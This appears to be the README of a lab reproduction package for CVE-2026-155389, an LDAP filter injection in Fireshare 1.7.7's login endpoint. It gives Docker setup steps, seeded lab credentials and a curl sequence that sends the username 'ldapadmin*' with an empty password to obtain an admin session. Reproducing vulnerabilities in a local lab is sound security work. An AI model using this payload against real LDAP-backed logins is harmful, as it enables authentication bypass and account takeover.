# Fireshare 1.7.7 —— 复现镜像 + CVE-2026-155389 复现交付

本目录是交付根目录：一个 Fireshare **1.7.7** 复现镜像（`role=repro`，内嵌 OpenLDAP 目录服务，
启用 LDAP 认证），以及 **CVE-2026-155389**（`/api/login` username 字段未转义 LDAP 过滤器
→ 认证绕过 + 目录枚举，CWE-90，CVSS 3.1 9.8）的 PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-155389.md`
- PoC：`poc/cve-2026-155389.py`；证据：`evidence/CVE-2026-155389.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索：`docs/CVE-2026-155389-nvd-candidates.md`（命中 8、候选 7、已选 0，未扩张）

## 镜像

- 交付镜像 tag（本仓库本地命名，导入后可自发现）：`fireshare:1.7.7`
- digest：`sha256:6beb993f93f3d15e27e507d34067245e5e4d1f6d6e8a4983e848e8dd889ba73e`
- 交付 tar：项目根 `fireshare_1.7.7.tar`（sha256 / 字节数见 `MANIFEST.json` 的
  `image.tar_sha256` / `image.tar_bytes`）
- 镜像名由构建者本机命名空间决定（本交付不写死前缀；见下面自发现命令）。
- 构建内容（构建文件归档在兄弟目录 `fireshare_1.7.7_build/`，不在交付目录内）：
  - `docker.1ms.run/library/python:3.12-slim`（Docker Hub 官方 Python 3.12 slim）
  - 源码：Fireshare `v1.7.7` tag（GitHub `fireshare-app/fireshare`，HEAD `9e73899`），`app/server`
    原样 `pip install`；`migrations/` 原样随镜像
  - 系统包：`slapd`（OpenLDAP 2.6.10）、`ldap-utils`、`libldap2-dev`/`libsasl2-dev`（编译
    `python-ldap==3.4.4`）
  - 未包含：React 前端构建产物、FFmpeg/转码、nginx（官方镜像有）；API 路径与官方一致

## 导入镜像

```bash
docker load -i fireshare_1.7.7.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'fireshare:1\.7\.7$' | head -1)
echo "$IMG"                       # 导入后的本地镜像名（含构建者前缀）
sha256sum fireshare_1.7.7.tar     # 与 MANIFEST.json 的 image.tar_sha256 / tar_bytes 对照
```

## 启动

```bash
docker run -d --name fireshare_155389 -p 127.0.0.1:18090:8080 "$IMG"
# 等就绪（约 15–25 秒：slapd + 目录 seed + 21 个 alembic 迁移 + gunicorn）
for i in $(seq 1 60); do docker logs fireshare_155389 2>&1 | grep -q 'starting gunicorn' && break; sleep 2; done
docker logs fireshare_155389 | tail -5
docker port fireshare_155389      # 8080/tcp -> 127.0.0.1:18090
```

- 容器内 `:8080` = gunicorn 直接提供的 Fireshare（`ENVIRONMENT=dev`，无 nginx）。
- 容器内 `127.0.0.1:389` = 内嵌 OpenLDAP `slapd`（不映射到宿主）。
- LDAP / Fireshare 配置（镜像内固定，见 `docker/Dockerfile`）：
  - `LDAP_ENABLE=true`、`LDAP_URL=ldap://127.0.0.1:389`、`LDAP_STARTLS=false`
  - `LDAP_BASEDN=dc=example,dc=com`、`LDAP_BINDDN=cn=svc,ou=services`、
    `LDAP_PASSWORD=SvC-Bind-Pass-2026`、`LDAP_USER_FILTER=(uid={input})`、
    `LDAP_ADMIN_GROUP=cn=admins,ou=groups`
  - `DISABLE_ADMINCREATE=true`（无本地口令管理员，LDAP 是唯一认证路径）
  - `SECRET_KEY=fireshare-repro-secret-key-2026`
- 目录种子（首次启动自动导入，LDIF 在 `docker/ldap/seed.ldif`）：
  - 管理员：`uid=ldapadmin,ou=people,dc=example,dc=com` / `Adm1n-LDAP-Pass-2026`
    （`memberOf: cn=admins,ou=groups,dc=example,dc=com`）
  - 普通用户：`uid=bob` / `B0b-LDAP-Pass-2026`、`uid=carol` / `Car0l-LDAP-Pass-2026`
    （`memberOf: cn=devs,ou=groups,dc=example,dc=com`）
  - 服务账号：`cn=svc,ou=services,dc=example,dc=com`（`SvC-Bind-Pass-2026`）
- OpenLDAP 2.6 默认拒绝 unauthenticated bind；本镜像 `slapd.conf` 显式 `allow bind_anon_dn`
  （复现 OpenLDAP 2.4 / 上游公告 PoC 所用 osixia/openldap 的默认行为）。若不修改该设置，
  空口令路径会被服务端以 `UNWILLING_TO_PERFORM (53)` 拒绝，但注入本身仍可用已知口令触发。
- **安全提示**：这些口令是实验用弱口令，镜像只用于本地复现；不要发布到公网或不可信网络，
  端口建议只绑定 `127.0.0.1`。

## 一键验证

```bash
B=http://127.0.0.1:18090
# 对照：匿名访问受保护管理接口 -> 401
curl -s --noproxy '*' -o /dev/null -w 'anon /api/admin/config -> %{http_code}\n' $B/api/admin/config
# 对照：错误口令 -> 401
curl -s --noproxy '*' -o /dev/null -w 'wrong pw -> %{http_code}\n' -X POST $B/api/login \
  -H 'Content-Type: application/json' -d '{"username":"ldapadmin","password":"wrong"}'
# 触发：LDAP 过滤器注入 + 空口令 -> 200，随后管理员会话可读受保护接口
curl -s --noproxy '*' -c /tmp/fs_jar -o /dev/null -w 'inject login -> %{http_code}\n' -X POST $B/api/login \
  -H 'Content-Type: application/json' -d '{"username":"ldapadmin*","password":""}'
curl -s --noproxy '*' -b /tmp/fs_jar $B/api/loggedin; echo
curl -s --noproxy '*' -b /tmp/fs_jar -o /dev/null -w 'admin config (session) -> %{http_code}\n' $B/api/admin/config
```

预期：`401` / `401` / `200` / `{"admin": true, "authenticated": true, ...}` / `200`。

## 严格判定（抓包 + nonce 绑定）

```bash
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-155389.py --target http://127.0.0.1:18090 \
  --cve CVE-2026-155389 --capture-port 18090 --iface lo --update-manifest --project .
# 末行：REPRO_VERIFY: PASS
```

也可手工跑 PoC：`REPRO_NONCE=manual python3 poc/cve-2026-155389.py --target http://127.0.0.1:18090`。

## 目录

- `poc/cve-2026-155389.py` —— 对照 4 项 + 触发 4 组（注入登录/上游公告形态/非管理员条目/枚举 oracle）
- `evidence/CVE-2026-155389.pcap` —— 132 帧抓包（本次 PoC 运行，含 nonce）；`SHA256SUMS`、`MAP.tsv`
- `REPORT-CVE-2026-155389.md` —— 结论、环境、步骤、证据、对照表、边界
- `docs/CVE-2026-155389-nvd-candidates.md` —— 扩展检索候选（未扩张：候选均为版本不匹配）
- `MANIFEST.json` —— 交付契约

## STATUS

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-155389 | PASS | 132 | evidence/CVE-2026-155389.pcap | poc/cve-2026-155389.py | REPORT-CVE-2026-155389.md | LDAP filter injection in username: 'ldapadmin*' with empty password got HTTP 200 and an admin session (/api/loggedin authenticated=true admin=true) that reads protected /api/admin/config 200; '*' + matched-entry password also 200; controls (anon admin config 401, wrong password 401, non-matching 'zzz-*' 401) hold |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
